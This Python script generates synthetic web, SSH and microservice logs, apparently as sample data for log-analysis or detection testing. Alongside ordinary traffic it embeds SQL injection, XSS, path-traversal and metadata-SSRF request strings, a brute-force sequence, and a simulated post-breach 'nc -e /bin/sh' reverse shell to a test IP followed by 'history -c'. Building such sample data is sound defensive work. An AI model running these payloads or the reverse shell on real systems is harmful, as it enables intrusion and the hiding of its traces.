import os
import json
from datetime import datetime, timedelta

os.makedirs("sample_logs", exist_ok=True)
base_time = datetime(2026, 10, 9, 8, 0, 0)

# ==============================================================================
# 1. Web Access Log (Apache / Nginx Combined format)
# ==============================================================================
web_lines = []
ips = ["192.168.1.105", "10.0.4.12", "198.51.100.42", "203.0.113.195", "198.51.100.88", "172.16.0.50"]
agents = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/119.0",
    "curl/8.4.0",
    "sqlmap/1.7.2#stable (https://sqlmap.org)"
]

# Normal traffic
for i in range(75):
    t = base_time + timedelta(seconds=i * 40)
    t_str = t.strftime("%d/%b/%Y:%H:%M:%S +0000")
    ip = ips[i % 3]
    ua = agents[i % 3]
    if i % 15 == 0:
        web_lines.append(f'{ip} - - [{t_str}] "GET /api/v1/health HTTP/1.1" 200 64 "-" "{ua}"')
    elif i % 7 == 0:
        web_lines.append(f'{ip} - alice [{t_str}] "GET /dashboard HTTP/1.1" 200 4820 "http://example.com/" "{ua}"')
    elif i % 5 == 0:
        web_lines.append(f'{ip} - bob [{t_str}] "POST /api/v1/login HTTP/1.1" 200 312 "http://example.com/login" "{ua}"')
    elif i % 4 == 0:
        web_lines.append(f'{ip} - - [{t_str}] "GET /assets/style.css HTTP/1.1" 304 0 "http://example.com/dashboard" "{ua}"')
    elif i % 9 == 0:
        web_lines.append(f'{ip} - - [{t_str}] "GET /static/app.js HTTP/1.1" 200 15420 "http://example.com/" "{ua}"')
    elif i % 11 == 0:
        web_lines.append(f'{ip} - - [{t_str}] "GET /missing-page HTTP/1.1" 404 182 "http://example.com/" "{ua}"')
    else:
        web_lines.append(f'{ip} - - [{t_str}] "GET /products?category=electronics HTTP/1.1" 200 3210 "http://example.com/" "{ua}"')

# Scanning / Probing
scanner = "198.51.100.88"
t_probe = base_time + timedelta(hours=1, minutes=30)
probes = ["/.env", "/.git/config", "/wp-login.php", "/phpmyadmin/", "/config.json", "/server-status"]
for idx, probe in enumerate(probes):
    t = t_probe + timedelta(seconds=idx * 6)
    t_str = t.strftime("%d/%b/%Y:%H:%M:%S +0000")
    web_lines.append(f'{scanner} - - [{t_str}] "GET {probe} HTTP/1.1" 404 162 "-" "curl/8.4.0"')

# Exploitation attempts
attacker = "203.0.113.195"
t_attack = base_time + timedelta(hours=2)
attacks = [
    ("GET", "/search?q=test%27%20OR%201=1--", 400, "sqlmap/1.7.2#stable"),
    ("GET", "/items?id=1%20UNION%20SELECT%20username,password%20FROM%20users--", 403, "sqlmap/1.7.2#stable"),
    ("GET", "/search?q=%3Cscript%3Ealert(1)%3C/script%3E", 400, agents[0]),
    ("GET", "/download?file=../../../../etc/passwd", 403, "curl/8.4.0"),
    ("POST", "/api/users?debug=1%20AND%20SLEEP(5)", 500, "sqlmap/1.7.2#stable"),
    ("GET", "/admin/login?redirect=http://169.254.169.254/latest/meta-data/", 403, "curl/8.4.0"),
]
for idx, (method, path, status, ua) in enumerate(attacks):
    t = t_attack + timedelta(seconds=idx * 12)
    t_str = t.strftime("%d/%b/%Y:%H:%M:%S +0000")
    web_lines.append(f'{attacker} - - [{t_str}] "{method} {path} HTTP/1.1" {status} 420 "-" "{ua}"')

with open("sample_logs/web_server_access.log", "w", encoding="utf-8") as f:
    f.write("\n".join(web_lines) + "\n")


# ==============================================================================
# 2. Linux OpenSSH & Syslog (auth.log)
# ==============================================================================
ssh_lines = []
ssh_base = datetime(2026, 10, 9, 14, 0, 0)

# Normal service startup and legit logins
ssh_lines.append("Oct  9 14:00:01 web-prod-01 systemd[1]: Starting OpenSSH server daemon...")
ssh_lines.append("Oct  9 14:00:01 web-prod-01 sshd[1042]: Server listening on 0.0.0.0 port 22.")
ssh_lines.append("Oct  9 14:00:01 web-prod-01 sshd[1042]: Server listening on :: port 22.")
ssh_lines.append("Oct  9 14:02:15 web-prod-01 sshd[1120]: Accepted publickey for admin from 10.0.0.50 port 54312 ssh2: RSA SHA256:7uK3f2...")
ssh_lines.append("Oct  9 14:02:15 web-prod-01 sshd[1120]: pam_unix(sshd:session): session opened for user admin(uid=1000) by (uid=0)")
ssh_lines.append("Oct  9 14:05:22 web-prod-01 sudo:    admin : TTY=pts/0 ; PWD=/home/admin ; USER=root ; COMMAND=/bin/systemctl status nginx")
ssh_lines.append("Oct  9 14:05:22 web-prod-01 sudo: pam_unix(sudo:session): session opened for user root(uid=0) by admin(uid=1000)")
ssh_lines.append("Oct  9 14:10:00 web-prod-01 CRON[1205]: pam_unix(cron:session): session opened for user root(uid=0) by (uid=0)")
ssh_lines.append("Oct  9 14:10:01 web-prod-01 CRON[1205]: pam_unix(cron:session): session closed for user root")

# SSH Brute Force from an external host
brute_ip = "198.51.100.77"
users = ["root", "admin", "test", "oracle", "postgres", "guest", "ubuntu", "user"]
for i in range(35):
    t = ssh_base + timedelta(minutes=15, seconds=i * 4)
    t_str = t.strftime("Oct  9 %H:%M:%S")
    target_user = users[i % len(users)]
    pid = 2000 + i
    ssh_lines.append(f"{t_str} web-prod-01 sshd[{pid}]: Failed password for {target_user} from {brute_ip} port {45000+i} ssh2")

# Successful breach and anti-forensics attempt
t_breach = ssh_base + timedelta(minutes=18)
ssh_lines.append(f"{t_breach.strftime('Oct  9 %H:%M:%S')} web-prod-01 sshd[2088]: Accepted password for root from {brute_ip} port 45120 ssh2")
ssh_lines.append(f"{t_breach.strftime('Oct  9 %H:%M:%S')} web-prod-01 sshd[2088]: pam_unix(sshd:session): session opened for user root(uid=0) by (uid=0)")
t_cmd1 = t_breach + timedelta(seconds=15)
ssh_lines.append(f"{t_cmd1.strftime('Oct  9 %H:%M:%S')} web-prod-01 bash[2100]: whoami")
t_cmd2 = t_breach + timedelta(seconds=30)
ssh_lines.append(f"{t_cmd2.strftime('Oct  9 %H:%M:%S')} web-prod-01 bash[2100]: nc -e /bin/sh 198.51.100.77 4444")
t_cmd3 = t_breach + timedelta(seconds=45)
ssh_lines.append(f"{t_cmd3.strftime('Oct  9 %H:%M:%S')} web-prod-01 bash[2100]: history -c")

with open("sample_logs/linux_auth_ssh.log", "w", encoding="utf-8") as f:
    f.write("\n".join(ssh_lines) + "\n")


# ==============================================================================
# 3. Application JSON Lines (Microservices)
# ==============================================================================
json_records = []
json_base = datetime(2026, 10, 9, 10, 0, 0)
services = ["gateway-api", "auth-service", "order-service", "payment-service", "notification-worker"]
hosts = ["node-01.us-east", "node-02.us-east", "node-03.us-west"]

for i in range(80):
    t = json_base + timedelta(seconds=i * 25)
    t_str = t.strftime("%Y-%m-%dT%H:%M:%SZ")
    svc = services[i % len(services)]
    host = hosts[i % len(hosts)]
    
    if i % 18 == 0:
        record = {
            "timestamp": t_str,
            "level": "CRITICAL",
            "service": "payment-service",
            "host": host,
            "ip": "10.0.1.25",
            "message": "Payment gateway timeout after 3 retries; circuit breaker opened",
            "status_code": 504
        }
    elif i % 10 == 0:
        record = {
            "timestamp": t_str,
            "level": "ERROR",
            "service": "order-service",
            "host": host,
            "ip": "10.0.2.14",
            "username": "customer_492",
            "message": "Database connection pool exhausted: java.sql.SQLException: connection pool timeout",
            "status_code": 500
        }
    elif i % 7 == 0:
        record = {
            "timestamp": t_str,
            "level": "WARNING",
            "service": "auth-service",
            "host": host,
            "ip": "198.51.100.42",
            "username": "charlie",
            "message": "JWT token near expiration; refresh token requested",
            "status_code": 200
        }
    elif i % 5 == 0:
        record = {
            "timestamp": t_str,
            "level": "INFO",
            "service": "gateway-api",
            "host": host,
            "ip": "192.168.1.105",
            "method": "POST",
            "path": "/api/v2/orders",
            "status_code": 201,
            "message": "Order created successfully for customer_112"
        }
    else:
        record = {
            "timestamp": t_str,
            "level": "INFO",
            "service": svc,
            "host": host,
            "ip": "10.0.0.8",
            "method": "GET",
            "path": "/health",
            "status_code": 200,
            "message": f"Health check passed for {svc}"
        }
    json_records.append(json.dumps(record))

with open("sample_logs/application_microservice.json", "w", encoding="utf-8") as f:
    f.write("\n".join(json_records) + "\n")

print("Generated 3 sample log files successfully in sample_logs/!")
